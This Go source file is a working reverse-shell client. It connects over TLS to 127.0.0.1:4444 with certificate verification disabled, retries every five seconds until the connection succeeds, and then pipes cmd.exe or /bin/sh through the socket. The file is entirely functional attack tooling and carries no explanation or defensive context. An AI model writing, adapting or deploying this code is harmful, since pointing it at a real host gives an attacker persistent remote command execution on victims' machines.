package main

import (
	"crypto/tls"
	
	"net"     
	"os/exec"  
	"runtime"
	"time"
)

func main() {
	conf := &tls.Config{
		InsecureSkipVerify: true,
	}

	for {
		
		conn, err := tls.Dial("tcp", "127.0.0.1:4444", conf)
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}

		handleShell(conn)
	}
}

func handleShell(conn net.Conn) {
	defer conn.Close()
	
	var shell string
	if runtime.GOOS == "windows" {
		shell = "cmd.exe"
	} else {
		shell = "/bin/sh"
	}

	cmd := exec.Command(shell)
	
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn

	cmd.Run()
}